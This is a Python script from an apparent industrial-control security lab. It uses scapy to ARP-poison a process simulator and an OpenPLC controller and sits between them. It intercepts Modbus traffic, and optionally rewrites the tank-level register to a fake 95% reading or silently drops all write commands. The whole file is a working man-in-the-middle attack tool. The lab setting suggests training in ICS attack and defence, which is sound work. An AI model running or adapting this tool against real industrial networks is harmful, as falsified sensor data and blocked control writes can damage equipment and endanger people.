#!/usr/bin/env python3
"""
Lab 7 — ARP Man-in-the-Middle
Positions the attacker between the Process Simulator and OpenPLC.
Intercepts all Modbus traffic, optionally modifying sensor data in-flight.

Requires: NET_ADMIN + NET_RAW capabilities (set in docker-compose.yml)

Run:
  python3 scripts/07_mitm.py               # intercept only
  python3 scripts/07_mitm.py --modify       # also modify HR0 writes (fake high level)
  python3 scripts/07_mitm.py --drop-writes  # drop all FC16 writes (freeze PLC inputs)
"""
import os, sys, time, threading, subprocess, struct, argparse

try:
    from scapy.all import (ARP, Ether, IP, TCP, Raw,
                            sendp, sniff, srp, get_if_hwaddr, conf, send)
    conf.verb = 0
except ImportError:
    print("[!] scapy not installed: pip install scapy")
    sys.exit(1)

from colorama import Fore, Style, init
init(autoreset=True)

PLC_IP  = os.getenv("PLC_IP", "192.168.10.10")
SIM_IP  = os.getenv("SIM_IP", "192.168.10.50")   # simulator
IFACE   = "eth0"

stats    = {"intercepted": 0, "modified": 0, "dropped": 0}
MODIFY   = False
DROP_WR  = False
stop_evt = threading.Event()


def get_mac(ip, timeout=3):
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    ans, _ = srp(pkt, timeout=timeout, iface=IFACE)
    return ans[0][1].hwsrc if ans else None


def arp_poison(target_ip, spoof_ip, target_mac):
    """Tell target that spoof_ip is at our MAC."""
    pkt = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip,
                                       hwdst=target_mac, psrc=spoof_ip)
    sendp(pkt, iface=IFACE, verbose=False)


def restore_arp(victim_ip, real_ip, victim_mac, real_mac):
    pkt = Ether(dst=victim_mac) / ARP(op=2, pdst=victim_ip, hwdst=victim_mac,
                                       psrc=real_ip, hwsrc=real_mac)
    sendp(pkt, iface=IFACE, count=3, verbose=False)


def enable_ip_forward():
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], capture_output=True)


def decode_modbus(raw):
    """Return human-readable description of a Modbus TCP PDU."""
    if len(raw) < 8:
        return ""
    fc = raw[7]
    FC = {1:"ReadCoils", 2:"ReadDI", 3:"ReadHR", 4:"ReadIR",
          5:"WriteSingleCoil", 6:"WriteSingleReg", 15:"WriteCoils", 16:"WriteMultiReg"}
    desc = FC.get(fc, f"FC{fc}")
    if fc in (3, 4, 1, 2) and len(raw) >= 12:
        addr  = struct.unpack(">H", raw[8:10])[0]
        count = struct.unpack(">H", raw[10:12])[0]
        desc += f"  addr={addr}  count={count}"
    elif fc in (6,) and len(raw) >= 12:
        addr = struct.unpack(">H", raw[8:10])[0]
        val  = struct.unpack(">H", raw[10:12])[0]
        desc += f"  addr={addr}  value={val}"
    elif fc == 16 and len(raw) >= 13:
        addr  = struct.unpack(">H", raw[8:10])[0]
        count = struct.unpack(">H", raw[10:12])[0]
        desc += f"  start_addr={addr}  count={count}"
        if addr == 0 and len(raw) >= 15:
            level = struct.unpack(">H", raw[13:15])[0]
            desc += f"  HR0(level)={level}({level/10:.1f}%)"
    return desc


def maybe_modify(pkt):
    """If FC16 write to HR0 (tank level), replace with fake high value (950)."""
    if not pkt.haslayer(Raw):
        return pkt, False
    raw = bytearray(pkt[Raw].load)
    if len(raw) < 15 or raw[7] != 0x10:
        return pkt, False
    addr = struct.unpack(">H", bytes(raw[8:10]))[0]
    if addr != 0:
        return pkt, False
    orig  = struct.unpack(">H", bytes(raw[13:15]))[0]
    fake  = 950
    raw[13:15] = struct.pack(">H", fake)
    pkt[Raw].load = bytes(raw)
    # Recompute IP/TCP checksums
    del pkt[IP].len; del pkt[IP].chksum; del pkt[TCP].chksum
    print(f"\n  {Fore.RED}[MODIFY] HR0: {orig} ({orig/10:.0f}%) → {fake} (95.0%){Style.RESET_ALL}")
    return pkt, True


def packet_handler(pkt):
    if not (pkt.haslayer(IP) and pkt.haslayer(TCP)):
        return
    src, dst = pkt[IP].src, pkt[IP].dst
    sport, dport = pkt[TCP].sport, pkt[TCP].dport

    if dport != 502 and sport != 502:
        return

    stats["intercepted"] += 1
    direction = f"{src} → {dst}"

    if pkt.haslayer(Raw) and len(pkt[Raw].load) >= 8:
        desc = decode_modbus(pkt[Raw].load)
        print(f"  [{stats['intercepted']:4d}] {direction:<36} {Fore.CYAN}{desc}{Style.RESET_ALL}")
    else:
        print(f"  [{stats['intercepted']:4d}] {direction:<36} (no payload)")

    # Optionally drop write requests
    if DROP_WR and pkt.haslayer(Raw) and len(pkt[Raw].load) >= 8:
        fc = pkt[Raw].load[7]
        if fc in (5, 6, 15, 16):
            stats["dropped"] += 1
            print(f"         {Fore.RED}[DROPPED write FC{fc}]{Style.RESET_ALL}")
            return  # Don't forward

    # Optionally modify
    if MODIFY and dport == 502:
        pkt, changed = maybe_modify(pkt)
        if changed:
            stats["modified"] += 1

    # Forward packet
    try:
        send(pkt, iface=IFACE, verbose=False)
    except Exception:
        pass


def poison_loop(plc_mac, sim_mac):
    while not stop_evt.is_set():
        arp_poison(PLC_IP, SIM_IP, plc_mac)
        arp_poison(SIM_IP, PLC_IP, sim_mac)
        time.sleep(2)


def main():
    global MODIFY, DROP_WR
    parser = argparse.ArgumentParser()
    parser.add_argument("--modify",      action="store_true", help="Modify sensor data in-flight")
    parser.add_argument("--drop-writes", action="store_true", help="Drop all Modbus write requests")
    args = parser.parse_args()
    MODIFY  = args.modify
    DROP_WR = args.drop_writes

    print(f"\n{Fore.RED}{'='*62}")
    print(f"  ARP MitM Attack  —  Sim ({SIM_IP}) ↔ PLC ({PLC_IP})")
    print(f"  Modify: {'ON' if MODIFY else 'OFF'}   Drop writes: {'ON' if DROP_WR else 'OFF'}")
    print(f"{'='*62}{Style.RESET_ALL}\n")

    print(f"{Fore.YELLOW}[*] Resolving MAC addresses...{Style.RESET_ALL}")
    plc_mac = get_mac(PLC_IP)
    sim_mac = get_mac(SIM_IP)
    our_mac = get_if_hwaddr(IFACE)

    if not plc_mac or not sim_mac:
        print(f"{Fore.RED}[!] Could not resolve MACs — are targets reachable?{Style.RESET_ALL}")
        sys.exit(1)

    print(f"  PLC ({PLC_IP}): {plc_mac}")
    print(f"  Sim ({SIM_IP}): {sim_mac}")
    print(f"  Us:             {our_mac}")

    enable_ip_forward()
    print(f"\n{Fore.GREEN}[+] IP forwarding enabled{Style.RESET_ALL}")

    poison_t = threading.Thread(target=poison_loop, args=(plc_mac, sim_mac), daemon=True)
    poison_t.start()
    print(f"{Fore.RED}[*] ARP poisoning active — Ctrl+C to stop\n{Style.RESET_ALL}")
    if MODIFY:
        print(f"{Fore.RED}[*] MODIFY MODE: Replacing real level with 950 (95%) in HR0 writes{Style.RESET_ALL}\n")
    if DROP_WR:
        print(f"{Fore.RED}[*] DROP MODE: All Modbus writes will be silently discarded{Style.RESET_ALL}\n")

    print(f"  {'#':<6} {'Source → Dest':<36} Operation")
    print(f"  {'-'*60}")

    try:
        sniff(iface=IFACE, filter="tcp port 502",
              prn=packet_handler, store=False)
    except KeyboardInterrupt:
        pass

    stop_evt.set()
    print(f"\n\n{Fore.YELLOW}[*] Restoring ARP tables...{Style.RESET_ALL}")
    restore_arp(PLC_IP, SIM_IP, plc_mac, sim_mac)
    restore_arp(SIM_IP, PLC_IP, sim_mac, plc_mac)
    print(f"  Intercepted: {stats['intercepted']}   "
          f"Modified: {stats['modified']}   "
          f"Dropped: {stats['dropped']}")
    print(f"  {Fore.GREEN}ARP restored.{Style.RESET_ALL}\n")


if __name__ == "__main__":
    main()
